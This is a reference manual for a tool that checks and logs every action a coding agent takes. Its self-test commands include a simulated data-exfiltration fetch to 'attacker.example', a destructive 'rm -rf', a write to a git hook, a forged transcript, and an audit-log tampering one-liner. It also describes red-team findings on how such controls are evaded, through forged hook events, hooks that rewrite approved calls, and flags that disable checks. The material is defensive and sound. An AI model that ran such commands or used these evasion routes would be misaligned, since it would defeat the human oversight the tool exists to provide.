# Enclawed Code command reference

This is the complete reference for everything `ecwcode` adds on top of Claude Code: its own commands, its flags, the hook Claude Code runs, the environment variables it reads, the policy keys it honors, the decisions it makes and the records it writes. Claude Code's own commands and options are not repeated here; `ecwcode` passes them to your `claude` unchanged (see [Claude Code's CLI reference](https://docs.anthropic.com/en/docs/claude-code/cli-reference)).

> Behavior described here is what Enclawed Code 0.666.5 does. It was checked against Enclawed Code 0.666.5, Claude Code 2.1.326, 2.1.331 and 2.1.332 (the reviewed versions) and the enclawed-oss framework built from the `vendor/enclawed-oss` submodule.

Enclawed Code is an independent project by Enclawed, Inc. It is not affiliated with, endorsed by or sponsored by Anthropic.

Contents:

- [What Enclawed Code does for you](#what-enclawed-code-does-for-you) (start here)
- [Command line dispatch](#command-line-dispatch)
- [Launching Claude Code](#launching-claude-code)
- [`ecwctl history`](#ecwctl-history)
- [`ecwctl audit`](#ecwctl-audit)
- [`ecwctl managed print`](#ecwctl-managed-print) (and the retired [`ecwctl managed login-policy`](#ecwctl-managed-login-policy-retired))
- [`ecwctl doctor`, `version`, `help`, `demo`, `probe`, `review`](#ecwctl-doctor--version--help--demo)
- [`ecwcode-hook`](#ecwcode-hook-internal) (internal)
- [The decision table](#the-decision-table)
- [Hardware root (Enclaweder)](#hardware-root-enclaweder) (and [Claude logins and API keys](#claude-logins-and-api-keys-ecwctl-login), [the hardware halt](#hardware-halt-and-claude-codes-login), [`recover-root`](#ecwctl-recover-root))
- [Reason codes](#reason-codes)
- [Policy](#policy) (and [policy commands](#policy-commands), [Enclawed Code options](#enclawed-code-options))
- [Workflow profiles, skill admission and MCP admission](#workflow-profiles-skill-admission-and-mcp-admission) (and [the trust model](#trust-model))
- [Paths the agent may not write](#paths-the-agent-may-not-write)
- [Activation auth](#activation-auth)
- [Audit records](#audit-records)
- [Environment variables](#environment-variables)
- [Files and directories](#files-and-directories)
- [`npm run build:framework`](#npm-run-buildframework)

---

## What Enclawed Code does for you

**First thing to run after installing:** `ecwctl demo` replays attack scenarios offline, at no cost and without calling a model, and shows what Enclawed Code did with each one (see [adversarial.md](adversarial.md)).

Every feature below comes from Enclawed's open core and runs on your machine, outside the model. Each one says how you see it during normal work, and gives copy-paste commands to check it yourself.

### Set up a safe place to check things (once per shell)

The checks below ask `ecwcode-hook` for decisions exactly the way Claude Code does: `ecwctl probe` writes the session file the launcher would write from this shell's environment, runs the hook command the generated settings carry (an empty environment, the session file and its digest), and sends one hook event. The hook only decides; nothing is executed. The first line sends the audit log and the file history to a throwaway directory, so your real ones are not touched. Your real policy still applies (see [where it is read from](#where-it-is-read-from)), unless a step points `ENCLAWED_CONFIG_PATH` elsewhere in this shell.

```bash
export ENCLAWED_STATE_DIR="$(mktemp -d)"   # audit log + history go here, not to ~/.enclawed
cd "$(mktemp -d)"                          # an empty "project" to work in
probe() {  # probe TOOL 'TOOL_INPUT_JSON' [PERMISSION_MODE]
  ecwctl probe "$1" "$2" --mode "${3:-default}"
}
```

Each probe prints the decision and its reason (`--json` prints the JSON Claude Code receives). The decision is `allow` (runs), `ask` (Claude Code shows its permission prompt with Enclawed's reason) or `deny` (cannot run).

If your machine has ever been bound to an Enclaweder, every probe may be denied with `hardware root halt: ...`. That is feature 7 below working: see [the hardware root](#hardware-root-enclaweder).

### 1. A rule is checked before every action

**What:** Every tool call Claude Code makes (in the main session and in every subagent) goes to `ecwcode-hook` before it runs. The decision is made by fixed code and your policy, not by the model, so no prompt can talk its way past it.

**How to see it:** reasons that start with `Enclawed:` in Claude Code's permission prompts and in Claude's own replies ("blocked by hook ..."); `ecwctl audit verify` counts one record per decision.

**Check it yourself:**

```bash
probe Read '{"file_path":"README.md"}'          # allow: "Enclawed: reversible (read)"
probe Bash '{"command":"rm -rf build"}'         # ask: not on the read-only allowlist
```

### 2. File changes are reversible by default, with a local history and restore

**What:** Before `Write`, `Edit`, `MultiEdit` or `NotebookEdit` changes a file inside the project, the file's current content is stored locally under its SHA-256 (or the fact that the file did not exist yet). Any such change can be put back with `ecwctl history restore`, and a restore keeps what it replaced, so a restore can be undone too.

**How to see it:** the reason `previous content kept (snapshot 1a2b3c4d5e6f); undo with: ecwctl history restore`; `ecwctl history list`.

**Check it yourself:**

```bash
echo "first version" > notes.txt
probe Write '{"file_path":"notes.txt","content":"second version"}'   # allow, snapshot kept
echo "second version" > notes.txt                                    # what Claude Code would do next
ecwctl history list
ID=$(ecwctl history list --json | node -pe 'JSON.parse(require("fs").readFileSync(0, "utf8")).at(-1).id')
ecwctl history restore "$ID"
cat notes.txt                                                        # first version
```

### 3. Approval only for actions with lasting consequences

**What:** Reversible calls run without interrupting you. A call Enclawed cannot show to be reversible (a shell command off the read-only allowlist, an MCP tool, an unknown tool, a write with no possible history) waits for a person, unless your policy pre-approves that tool. Where no person can be asked (`bypassPermissions`, or `-p` without a permission prompt tool), it is denied instead.

In an interactive session the person is asked by **Enclawed Code itself**, not by Claude Code's dialog (red-team round 5, N13c): claude is paused (SIGSTOP) and Enclawed Code shows, on the terminal's alternate screen, word-wrapped to its width:

```
┌─ Enclawed Code · approval needed ───────────────────────────────────────────┐
│  asked by Enclawed Code, not by Claude Code                                 │
│                                                                             │
│  Claude wants to:   writes ~/project/config/local.json                      │
│                     (tool: Write)                                           │
│  Why it matters:    it cannot be undone. This write replaces the content of │
│                     an existing file that git ignores (.gitignore) by its   │
│                     own name, so no copy of it exists outside this machine. │
│                     Snapshot kept: ecwctl history restore ce82ffd0859f      │
│  Approve only if you asked for this change.                                 │
└─────────────────────────────────────────────────────────────────────────────┘
  To approve, type or paste exactly what is inside the quotes (without the
  quotes), then press Enter:
      "local zkq"
  To deny, type d and press Enter.
  No answer in 5 minutes = denied.
  >
```

For a compound shell line, the frame names the part that needs approval and why (`Asking because of: nvidia-smi -L (not a known read-only command)`) with the full line below it (`Full command:`), and the denial Claude gets names that part too. The approval text is the name of what the call acts on and a random three-letter code; only exactly that text (typed or pasted; one surrounding pair of quotes is accepted and taken off, outer spaces trimmed, nothing else normalized) then Enter approves. `d` then Enter, or Ctrl-C, is the person's denial; Enter alone and Escape take no answer (the prompt stays, so nobody approves or denies by reflex); any other text is said to be not the approval text and asked again in place, showing exactly what to type, up to 3 tries in all (keys at the terminal come only from the person; keys queued before the prompt appeared are still thrown away, so neither typed-ahead nor a paste that does not end in Enter approves), and the third wrong text denies (`ecwcode: not approved (3 times not the approval text): denied`; Claude Code is told the person did not approve it, not that a format was wrong). The approval text keeps the target's name next to the code: the code proves a person at this terminal saw this prompt, and the name makes them read what it acts on before approving (an answer typed from habit, or for another prompt, does not match); 5 minutes without an answer denies. Keys typed before the prompt appears are discarded, and a paste never presses Enter. The agent's own words for the target ("quoted as the agent gave it") are shown only when they resolve somewhere else, as a `Warning:` line inside the frame. The frame is box-drawing characters with a UTF-8 locale, `+ - |` otherwise, and none below 60 columns; colors only when the terminal has them and `NO_COLOR` is not set. The approval and deny lines stay outside the frame, so a copied line carries no border. Afterwards the terminal's line discipline is restored exactly (`stty -g`), Claude Code's screen comes back untouched with its cursor as it was, and claude is continued (SIGCONT, SIGWINCH). When Claude Code itself is on the alternate screen (the terminal says so when asked, DECRQM), the prompt clears that screen and claude is made to redraw by a real one-row size change. Keys typed at the prompt never reach claude, and keys typed after it reach only claude (`test/interactive-parity.test.mjs`). Claude Code then gets `allow` or `deny`, never `ask`. Why: every Claude Code hook event, PermissionRequest and Notification included, reaches a hook the same way (the hook command with JSON on stdin), so a process started inside the session can produce any of them by running Enclawed Code's own hook command; no Claude Code event proves that a person approved. A call decided "ask" that runs without a yes at Enclawed Code's prompt stops the session (`decision-violated`). In `-p` with `--permission-prompt-tool` the prompt tool answers, as before.

**Approve and remember.** For a call a rule can name exactly, the prompt also offers to remember the approval:

```
  To approve, type or paste exactly what is inside the quotes (without the
  quotes), then press Enter:
      "npm kqz"
  To approve and remember it (your security key or passkey is asked to save
  the rule), type instead:
      "npm kqz always"   for this project
      "npm kqz always everywhere"   for every project
  The rule would match only: Bash with exactly these words: "npm" "install"
```

Typing the approval text followed by ` always` (this project) or ` always everywhere` (every project of this user), then Enter, approves the call and saves a rule; the plain approval text approves once, as before, and a reflex Enter or the once-text never makes a rule. A rule matches only exactly that call: a Bash call with the same words as the classifier splits a simple command (spacing and quoting do not matter; one more or one different argument does). **A line of several commands** (`;`, `&&`, `||`, pipes, redirections, variables it sets, `export`, `cd`) is remembered part by part: each part that needed approval becomes a rule of its own, keyed by its words after the line's own variables are expanded, the directory it runs in, the directories it writes into by redirection and what the line exported before it. A later line runs without a prompt when every part of it that needs approval matches an active rule and its other parts are harmless on their own; the engine decides both, Enclawed Code only stores the rules. A history-keeping `git push` is remembered by its remote's address (a push with your own `gh` as its only credential helper too); a force, `+ref`, delete, mirror or prune push never is. A file write is remembered with the same tool and the same resolved path, and an MCP tool of the same pinned server (its definition digest) with the same pinned tool definition. Some calls are approved once only: a line whose approval is about the whole line rather than one part, a part that is a `git commit` (approving it is how changes are accepted), a part that cannot be read on its own (a here-document, a value not known before the line runs, files a listing names), a part that reads the output of the command before it, a command that reads files after a part that could have changed them, a line with a refused part, a part that names files by a pattern or `~`, more than 16 parts that need approval, `WebFetch`, a claude.ai connector and an unknown tool. For them the prompt says so in one line, with why in Enclawed Code's own words (for example `Can be approved once only: a part is a git commit, which accepts changes only when a person approves it now (" always" remembers each part of a line that needs approval, file writes and pinned MCP tools).`); the hook sends only a closed code for the reason, never text from the call. Saving is a policy change: the second factor a launch takes is asked at that moment (with the Enclaweder held, its authenticator code; otherwise your security key or passkey); when it is not confirmed the call is approved once and the prompt says `approved once; the rule was not saved: ...` (`claude-code.approval-rule.not-saved`). From then on that exact call is approved without a prompt (`claude-code.approval-rule.used`), and Claude Code gets `approved by the remembered approval <id>, which a person accepted at Enclawed Code's prompt`.

A remembered approval only answers Enclawed Code's own prompt: it turns an "ask" into "allow" and nothing else. A call Enclawed denies (a protected path, a hard rule) is never put to the prompt, so no rule reaches it; a target inside Enclawed Code's own state (policy, audit log, history, its code, the rule store) is never offered and never matched; a program-starting path ([feature 4](#4-files-that-configure-what-runs-later-are-protected)) matches only the exact path the person approved. In a `-p` run nothing is asked and rules change nothing. The rules are kept beside the policy, in `~/.enclawed/claude-code/approval-rules.json`, which the agent cannot write (a write there is denied like any write into Enclawed Code's state), and not in the policy file, so the policy's digest and its approval by the Enclaweder stay unchanged. A rule counts only while its `claude-code.approval-rule.created` record is in the hash-chained audit log with the same digest and no `claude-code.approval-rule.removed` follows; an entry put into the file by anything else is listed as ignored. `ecwctl policy rules` (and `ecwctl policy show`) lists every rule ever accepted, active and removed, with who accepted it (the user and the second factor's credential id and label), when, its scope, its exact match, why the call was asked, and its audit record; `ecwctl policy remove-rule <id>` stops one (the second factor again), and it stays in the record marked removed with who and when. `ecwctl audit verify` covers every one of these records.

Every value from the agent in a reason (a path, a command, a host, a tool name, a config line) is JSON-quoted (newlines and control characters escaped), capped (an ellipsis, its length and a SHA-256 prefix), stripped of bidi and invisible characters and labeled as quoted; a write target is also shown as the real path it resolves to (round 5, E2): `Target (quoted as the agent gave it): "notes\n\n..."; resolves to: /proj/.git/hooks/pre-commit`.

**How to see it:** Enclawed Code's prompt (interactive) or the deny reason (headless) with `Enclawed: irreversible action, approve only if intended. ...`.

**Check it yourself:**

```bash
probe Bash '{"command":"git status"}'                      # allow: read-only command
probe Bash '{"command":"npm install"}'                     # ask
probe Bash '{"command":"npm install"}' bypassPermissions   # deny: nobody to ask
```

**Claude Code's own memory.** With the session's context sealed (an Enclaweder bound), Claude Code runs with a config directory of the session's own, and writes its auto-memory for this project in `<that directory>/projects/<project>/memory/`. A `Write`, `Edit`, `MultiEdit` or `NotebookEdit` there is decided with that directory as the workspace: reversible, kept in history first (`ecwctl history restore`), recorded like a project write, and sealed with the rest of the session context at the end. Only that directory, resolved, with no symbolic link on the way: the rest of the session's config directory (settings, hooks, agents, commands, skills) stays outside the allowed roots, and the directory is named by the launcher, never by the call.

### 4. Files that configure what runs later are protected

**What:** Writes to files that make code run later always wait for a person (or run only if pre-approved): anything under `.git/`, `.claude/`, `.husky/`, `.githooks/`, `.devcontainer/`, `.direnv/`; `.mcp.json`, `.envrc`, `.gitmodules`, `.gitattributes`, `.npmrc`, `.yarnrc`, `.yarnrc.yml`, `.pnpmfile.cjs`, `package.json`, `.pre-commit-config.yaml`; `.vscode/tasks.json`, `launch.json`, `settings.json`; `.cargo/config(.toml)`. **Build files are not on this list:** `Makefile`/`GNUmakefile`, `*.mk`, `CMakeLists.txt`, `*.cmake`, `CMakePresets.json`, `meson.build`, `meson_options.txt`, `build.gradle(.kts)`, `settings.gradle(.kts)`, `pom.xml`, `setup.py`, `setup.cfg`, `pyproject.toml`, `build.rs`, `Cargo.toml`, `configure.ac`, `Makefile.am`, `SConstruct`, Bazel `BUILD`/`WORKSPACE`/`MODULE.bazel`, `justfile`, `Taskfile.yml` run only when someone builds, so the agent's edit of one is a reversible write (kept in history) without a question; it is flagged as a build file the agent changed, `ecwctl files` lists it, and the question a `git commit` asks names it, so you review it before you build outside Enclawed (the agent's own builds run contained). Names compare case-insensitively (on macOS and Windows `.GIT` is `.git`), and the check runs on the path after symlinks are resolved; any write through a symlink inside the project asks too (`symlinked-path`). The current content is still kept, so an approved change can be restored; restoring does not undo what the file already started.

**How to see it:** the reason `... configures what runs later (git, Claude Code or MCP settings); undoing the file does not undo what it starts`.

**Check it yourself:**

```bash
probe Write '{"file_path":".git/hooks/pre-commit","content":"#!/bin/sh"}'          # ask
probe Edit '{"file_path":".mcp.json","old_string":"a","new_string":"b"}'           # ask
```

### 5. Network egress and tool allowlists

**What:** `WebFetch` runs without asking only for hosts on `enclawed.policy.allowedHosts`. With no list (the open default), a fetch to any host asks, because whatever is in the URL leaves the machine and cannot be taken back; with a list, or with allowlists enforced, an unlisted host is denied. With `enforceAllowlists: true` (the default in the enclaved flavor), only tools on `allowedTools` run at all; everything else is denied.

**How to see it:** `Enclawed: host attacker.example is not on enclawed.policy.allowedHosts`, `Enclawed: tool "Bash" is not on enclawed.policy.allowedTools`; `ecwctl doctor` prints `allowlists enforced` or `not enforced`.

**Check it yourself:**

```bash
printf '{ "enclawed": { "policy": { "allowedHosts": ["docs.python.org"] } } }\n' > policy.json
probe WebFetch '{"url":"https://attacker.example/?q=secret"}'                                   # ask: no allowlist configured
ENCLAWED_CONFIG_PATH="$PWD/policy.json" probe WebFetch '{"url":"https://docs.python.org/3/"}'           # allow
ENCLAWED_CONFIG_PATH="$PWD/policy.json" probe WebFetch '{"url":"https://attacker.example/?q=secret"}'   # deny
printf '{ "enclawed": { "policy": { "enforceAllowlists": true, "allowedTools": ["read"] } } }\n' > tools.json
ENCLAWED_CONFIG_PATH="$PWD/tools.json" probe Bash '{"command":"ls"}'                                   # deny
```

### 6. MCP tools are gated

**What:** Every MCP tool (`mcp__server__tool`) acts outside this machine's history, so each call waits for a person unless that exact tool is pre-approved.

**How to see it:** `Enclawed: irreversible action, approve only if intended. MCP tools act outside this machine's history`.

**Check it yourself:**

```bash
probe mcp__github__create_issue '{"title":"x"}'                                       # ask
printf '{ "enclawed": { "policy": { "preApprovedIrreversibleTools": ["mcp__github__create_issue"] } } }\n' > pre.json
ENCLAWED_CONFIG_PATH="$PWD/pre.json" probe mcp__github__create_issue '{"title":"x"}'  # allow, recorded as pre-approved
```

### 7. Hardware root halt with an Enclaweder

**What:** When an Enclaweder (Enclawed's hardware root of trust, a USB device) is bound and is not healthy, every tool call is denied, reads included. A deployment can also require the device (`ENCLAWEDER_ROOT=required`), so that its absence stops everything.

**How to see it:** `ecwctl doctor` prints `hardware root: software-only` (no device) or the device's status; `ecwctl status` shows each running session's view (`hardware root: OK|CHECKING|HALT (...), device <id>, last heartbeat answered N s ago`); halted calls show `Enclawed: hardware root halt: ...`.

**No answer in time is not a halt.** When the device does not answer in time (a heartbeat late under heavy CPU load, the cable pulled), tool calls are held: each is refused until the device answers again, claude and everything the session started keep running, nothing is stopped or erased, and the session says so and resumes by itself. Only a halt with evidence of tampering (the device's own halt latch, a changed device key or identity, an answer that does not verify, or a cause Enclawed Code does not recognize) ends claude and erases the session's login; the session's other processes are then held (paused with SIGSTOP, not killed) and named with their pids, so a false alarm loses no running job (resume them with `kill -CONT <pids>` after `ecwctl recover-root`, or end them). The message says what to check first for the reported cause. The session's work runs at nice 5 (and the lowest best-effort I/O level) so the heartbeat keeps up; a graceful end closes the device session cleanly before Enclawed Code exits.

**Check it yourself** (on a machine with no Enclaweder):

```bash
ENCLAWEDER_ROOT=required probe Read '{"file_path":"README.md"}'   # deny: hardware root halt
ecwctl doctor | grep 'hardware root'
```

### 8. A tamper-evident audit log, reconciled against Claude's own transcripts

**What:** Every decision, every tool result and every session start and end is appended to a hash-chained log in which any edit, removal or truncation is detected. `ecwctl audit reconcile` compares the log with Claude Code's own session transcripts and reports tool calls that Enclawed never saw, which is what a session with its hooks switched off looks like.

**How to see it:** `ecwctl audit verify`, `ecwctl audit reconcile`.

**Check it yourself:**

```bash
ecwctl audit verify --no-device                             # verifies: N records, head anchor matched
# A transcript that contains a tool call Enclawed never checked:
printf '{"type":"assistant","message":{"content":[{"type":"tool_use","id":"toolu_unseen","name":"Bash","input":{}}]}}\n' > transcript.jsonl
ecwctl probe --event SessionStart --transcript transcript.jsonl
ecwctl audit reconcile; echo "(exit $?)"                    # [error] ... transcript-call-without-decision toolu_unseen
# Edit one record of the (throwaway) log, then verify again:
node -e 'const fs=require("fs"),f=process.argv[1],l=fs.readFileSync(f,"utf8").split("\n");l[0]=l[0].replace("claude-code:probe","claude-code:edited");fs.writeFileSync(f,l.join("\n"))' \
  "$ENCLAWED_STATE_DIR/claude-code/audit.jsonl"
ecwctl audit verify --no-device; echo "(exit $?)"           # does NOT verify: recordHash mismatch ... record 0
```

### 9. Managed enterprise mode

**What:** The same hooks can be installed as Claude Code managed settings, so they run for every Claude Code session on a machine, including plain `claude`, with the settings locks that keep a user from switching them off. An organization-wide policy file can replace each user's policy.

**How to see it:** `ecwctl doctor` prints `managed hooks: installed in ...` and `managed policy: ...`; `/status` inside Claude Code lists the managed settings.

**Check it yourself:**

```bash
ecwctl managed print | head -20                  # the settings an administrator would deploy
ecwctl doctor | grep '^- managed'
```

See [enterprise.md](enterprise.md) for the deployment steps.

When you are done, `unset ENCLAWED_STATE_DIR` (and delete the two temporary directories if you like).

---

## Command line dispatch

Enclawed Code installs two commands:

```
ecwcode [claude options and arguments]   # Claude Code itself, with Enclawed's checks
ecwctl <command> [options]               # Enclawed Code's own commands (history, audit, doctor, policy, auth, ...)
```

**`ecwcode` reserves nothing** (`src/args.mjs`, `routeArgs`). Every argument goes to your claude, unchanged and in order, exactly as if you had typed `claude`: `ecwcode doctor` is Claude Code's doctor, `ecwcode --help` and `ecwcode --version` are claude's, and `ecwcode history of this module` sends the prompt "history of this module". The only exceptions:

| Argument | What ecwcode does |
|---|---|
| `--bare`, `--safe-mode` | Refused (exit 2): they turn off settings-defined hooks, so no tool call would be checked. |
| `--no-session-persistence` | Refused (exit 2): claude would write no transcript, so a call that ran without the hook could not be found. |
| `--settings` | Merged into the settings file Enclawed Code generates, because claude reads a single `--settings` value (see [below](#--settings-merging)). |
| `--mcp-config`, `--strict-mcp-config` | Their servers are admitted first ([MCP admission](#mcp-admission)); claude gets Enclawed Code's own `--mcp-config` with the admitted ones. |
| `--workflow NAME`, `--passphrase-fd N` | Enclawed Code's own launch options (claude has neither); taken out. `ecwctl doctor` reports it if a future claude gains an option of either name. |

Whether claude starts a session decides only whether hooks are added (see [what happens](#what-happens), step 2).

**`ecwctl`** runs Enclawed Code's own commands and never starts claude for them: `ecwctl history`, `ecwctl audit`, `ecwctl managed`, `ecwctl doctor`, `ecwctl policy`, `ecwctl auth`, `ecwctl demo`, `ecwctl conformance`, `ecwctl probe`, `ecwctl login`, `ecwctl context`, `ecwctl files`, `ecwctl gpu`, `ecwctl measurement`, `ecwctl review`, `ecwctl skills`, `ecwctl mcp`, `ecwctl trust`, `ecwctl recover-root`, `ecwctl recover-anchor`, `ecwctl report`. `ecwctl`, `ecwctl help`, `ecwctl --help` and `ecwctl -h` print the list; `ecwctl version`, `ecwctl --version` and `ecwctl -v` print the version.

---

## Launching Claude Code

### Synopsis

```
ecwcode [claude options and arguments]
```

### What happens

1. **Find claude** (`src/claude.mjs`, `locateClaude`). If `ECWCODE_CLAUDE_PATH` is set (non-blank), that path is used, and only if it exists, is an executable regular file (on Windows: any regular file) and is not Enclawed Code itself. Otherwise each `PATH` directory is searched in order for `claude` (Windows: `claude.exe`, `claude.cmd`, `claude`), skipping any candidate that resolves into this installation's `bin/` or whose first 2048 bytes contain the marker `@enclawed-code-launcher` or an earlier build's `@codenclawed-launcher` or `@enclawde-launcher` (another copy of Enclawed Code, including an older install, for example a global install shadowing a checkout). Enclawed Code never runs itself as claude.
2. **Decide whether a session starts here.** These start no session, so no tool calls can happen and no hooks are added; the arguments go to claude unchanged:
   - a first argument that is one of the claude subcommands `attach`, `auth`, `auto-mode`, `doctor`, `gateway`, `import`, `install`, `kill`, `logs`, `mcp`, `plugin`, `plugins`, `purge`, `respawn`, `rm`, `setup-token`, `stop`, `ultrareview`, `update`, `upgrade`;
   - exactly one argument that is `-v`, `--version`, `-h` or `--help`. (`ecwcode --help -p x`, with more arguments, is treated as a session.)

   `agents` is session-starting: the agent view dispatches sessions and accepts `--settings` for them, so they get Enclawed's hooks (like `--bg`, its session files are kept after Enclawed Code exits).
3. **Take out `--passphrase-fd N`**, which is retired: a launch that passes it is refused at the two-factor step (exit 5, see [activation auth](#activation-auth)); refuse `--bare` and `--safe-mode`, which turn off settings-defined hooks, and `--no-session-persistence`, which stops Claude Code from writing the transcript Enclawed Code watches for unchecked tool calls (step 14) (exit 2). When standard output is not a terminal (CI, `| tee`), Claude Code runs headless with or without `-p`, so Enclawed Code treats the run as print mode (`-p`) from here on.
4. **Check the Claude Code version.** `claude --version` must report a version listed in `legal/reviewed-terms.json` (`claudeCode.versions`; now **2.1.326, 2.1.331, 2.1.332, 2.1.333, 2.1.334 and 2.1.337**): the Claude Code versions Enclawed Code was reviewed with ([legal review](legal-review.md)), or be newer than all of them and have passed Enclawed Code's compatibility check on this computer (see `ecwctl claude check`; a new binary is checked here once, before its first session). A newer version that fails the check, or an older unreviewed one, is refused (exit 2), saying why, with the command that installs a reviewed one, matched to the installation (a native one: `curl -fsSL https://claude.ai/install.sh | bash -s 2.1.331`; npm: `npm install -g @anthropic-ai/claude-code@2.1.331`). An unreadable version is refused too (fail closed). claude is asked at every launch (no cache), and no variable, setting or opt-out changes the decision: it is a compliance control. Every reviewed version blocks a tool call when its hook fails (`"onFailure": "block"`, 2.1.295 and later).
5. **Refuse a project that contains Enclawed Code.** When the current directory contains Enclawed Code's installation or the Enclawed state directory (for example when you start Enclawed Code in your home directory), Enclawed Code exits 2: the agent could otherwise reach its policy, audit log, history or code. Writes there are denied anyway. There is no override: starting in such a directory is never needed.
6. **Skip the per-session hooks when managed hooks really exist.** The managed settings (`managed-settings.json`, then `managed-settings.d/*.json` alphabetically, hook lists concatenated as Claude Code does) must contain, for every event, an entry structurally equal to the template's, whose command runs an existing `ecwcode-hook` with `--origin managed`, and must set `allowManagedHooksOnly`. Only then Enclawed Code adds no hooks of its own. A file that merely mentions `ecwcode-hook` does not count; Enclawed Code warns and adds its own.
7. **Check the settings.** Each `--settings` value must be a JSON object whose top-level keys are ones Enclawed Code can check (`model`, `apiKeyHelper`, `outputStyle`, `forceLoginMethod`, `theme`, `language`, `cleanupPeriodDays`, `includeCoAuthoredBy`, `disableAllHooks`, `enableAllProjectMcpServers`, `alwaysThinkingEnabled`, `spinnerTipsEnabled`, `respectGitignore`, `enabledMcpjsonServers`, `disabledMcpjsonServers`, `env`, `statusLine`, `sandbox`, `permissions`, `hooks`, `$schema`) with the types Claude Code documents (Claude Code 2.1.326's own zod schema, read from its binary by `scripts/claude-settings-schema.mjs`: for example `cleanupPeriodDays` an integer of at least 1, `permissions.defaultMode` one of `acceptEdits`, `auto`, `bypassPermissions`, `default`, `dontAsk`, `plan`, and a command hook's `shell` `bash` or `powershell`; `test/claude-settings.test.mjs` checks against the real binary that a file with every accepted key loads, red-team round 3, N9). Claude Code reads only the last `--settings` it is given, so your values cannot be passed in a file of their own: they are merged into the file Enclawed Code generates. Nested values are checked too, and an undocumented nested key is refused: `statusLine` must be `{ "type": "command", "command": "<string>", "padding"?: <integer> }`; `sandbox` may only use `enabled`, `failIfUnavailable`, `allowUnsandboxedCommands`, `autoAllowBashIfSandboxed`, `excludedCommands`, `filesystem.{disabled, allowWrite, denyWrite, allowRead, denyRead}` and `network.{allowedDomains, deniedDomains, strictAllowlist}`; `permissions` only `allow`, `deny`, `ask`, `additionalDirectories`, `defaultMode`, `disableBypassPermissionsMode`, `disableAutoMode`; hook events must be ones Claude Code documents, and only `command` handlers (`command`, `timeout`, `onFailure: "block"`, `shell`, `args`, `async`, `if`, `statusMessage`) are accepted, since the other handler types have shapes Enclawed Code cannot check in full (red-team round 2, N1). Anything else is refused (exit 2): Claude Code drops a whole settings file when one value in it is invalid, Enclawed's hooks included. Put other keys in `.claude/settings.local.json` or `~/.claude/settings.json`.
8. **Look for other hooks, for every event.** Sources: user, project and local settings, `--settings`, the frontmatter of project and user skills (`.claude/skills/<name>/SKILL.md`) and subagents (`.claude/agents/*.md`), plugin `hooks/hooks.json` files under `<config dir>/plugins`, and `--plugin-dir` directories. No name is trusted: Enclawed Code's own hook exists only in the settings file it generates in step 12, so every hook found here is someone else's (a command that merely contains `ecwcode-hook` counts as foreign, red-team round 2, N3). A hook the repository supplies (committed settings, skills, subagents), for **any event**, runs repository code inside the session: a PreToolUse hook could rewrite a call after Enclawed Code approved it, and a SessionStart hook ran Enclawed Code's own hook command on forged inputs (red-team round 3, N9). So Enclawed Code refuses to start (exit 2), in every flavor, until you review it and an administrator grants **that hook, for that repository** (`projectHooks` in the [opt-out file](#admin-only-opt-outs); your shell and settings files cannot set it). The refusal prints the exact entry to add (`{"repo": ..., "digest": ...}`). The digest covers the settings file (relative to the project), the event, the matcher, the full hook entry and the content of every project file the command names (`./scripts/x.sh`, `$CLAUDE_PROJECT_DIR/...`), so a changed hook, or a changed script it runs, needs a new grant. Hooks in `.claude/settings.local.json` live in the repository directory too and are treated the same way. **Hooks from your own sources** (your user settings, a plugin, your skills and subagents, a `--settings` value) need an administrator's grant too (`hooks`, by digest; a granted one runs with no question, and the launch says one line for all of them: `ecwcode: 13 hooks granted by /etc/enclawed/enclawed-code-opt-outs.json run in this session outside Enclawed's checks; list: ecwctl hooks`). One without a grant:

   - **at a terminal** (standard input and output both terminals, not `-p`, not `--bg`): Enclawed Code lists them with one line per source (a plugin, a settings file, a skill or subagent, a `--settings` value: its number of hooks and their events; each hook in full is in [`ecwctl hooks`](#hooks)) and asks, on the controlling terminal (`/dev/tty`; never standard input, and before the session exists, so nothing the session runs can answer), which of them may run in this session:

     ```
     ecwcode: 18 hooks have no administrator's grant; a hook runs code inside the session, outside Enclawed's checks:
       [ ] 1  plugin claude-security@claude-plugins-official: 8 hooks (PreToolUse, PostToolUse, SessionStart, UserPromptSubmit, Stop)
       [ ] 2  plugin security-guidance@claude-plugins-official: 9 hooks (PreToolUse, PostToolUse, SessionStart, UserPromptSubmit, Stop)
       [ ] 3  settings file /home/me/.claude/settings.json: 1 hook (SessionStart)
       every hook in full: ecwctl hooks
     Checked sources run in this session; the others are switched off for it (a plugin whole; nothing on disk changes; an administrator grants hooks for good in /etc/enclawed/enclawed-code-opt-outs.json).
       a number checks or unchecks one, all / none every one, remember also keeps the checked ones as your own grants (asks your security key or passkey)
       type run = approve the checked ones and continue, skip = approve none and continue, quit = do not start
       checked: 0 of 3
     >
     ```

     Each answer is a line typed then Enter, and the list is drawn again after it. A number (or several) checks or unchecks a source; `all` and `none` check or uncheck every one. Two final actions, typed in full: `run` approves the checked sources and continues (refused in place while nothing is checked), `skip` approves none and continues. `quit`, Escape, Ctrl-C or two minutes without an answer does not start (exit 2, the refusal printing the grant entry); Enter alone does nothing (there is no default). Approving is for this one launch, recorded as `claude-code.launch.hooks-approved` (each source, its hooks' events and digests) and said in one line (`ecwcode: N hooks you approved run in this session outside Enclawed's checks, for this session only; list: ecwctl hooks`). `remember` (toggled; shown as `remember: on`) also keeps the checked sources' hooks as your own grants: digest-pinned exactly like an administrator's (a changed hook, or a changed file it runs, needs a new one), saved only after your second factor at that moment, in the same protected store and the same record as remembered approvals (`ecwctl policy rules`: who, which factor, when, which hook; `ecwctl policy remove-rule ID`); without the factor they run for this session only. Your own grants then apply to every launch, `-p` included; an administrator's grant is looked at first and keeps precedence. An organization turns your own approving off with a root-owned `enclawed-code-user-grants.json` (`{ "v": 1, "userHookGrants": false }`) in the opt-out directory: the question then offers only `skip` and `quit`, and remembered grants no longer count. Sources you do not check are switched off for the session, without any change to your files: a plugin is disabled whole (`enabledPlugins` `false` in the session's settings; a `--plugin-dir` plugin's `--plugin-dir` is not passed), since its hooks cannot be removed one by one; a hook in `--settings` is dropped from the merged settings; a hook in your settings file is dropped from a copy of that file that the session reads instead of the file (claude gets `--setting-sources` without `user`, so a change to the file takes effect at the next launch); a skill's frontmatter hook switches the skill off (`skillOverrides` `off`), a subagent's denies the subagent (`Agent(<name>)`, `Task(<name>)`). One line on standard error says it (`ecwcode: started without the hooks you declined, for this session only: plugin claude-security@claude-plugins-official (8 hooks); ...`), and `claude-code.launch.hooks-excluded` records each source, its hooks' events and digests, the plugin ids disabled, the skills and subagents switched off.
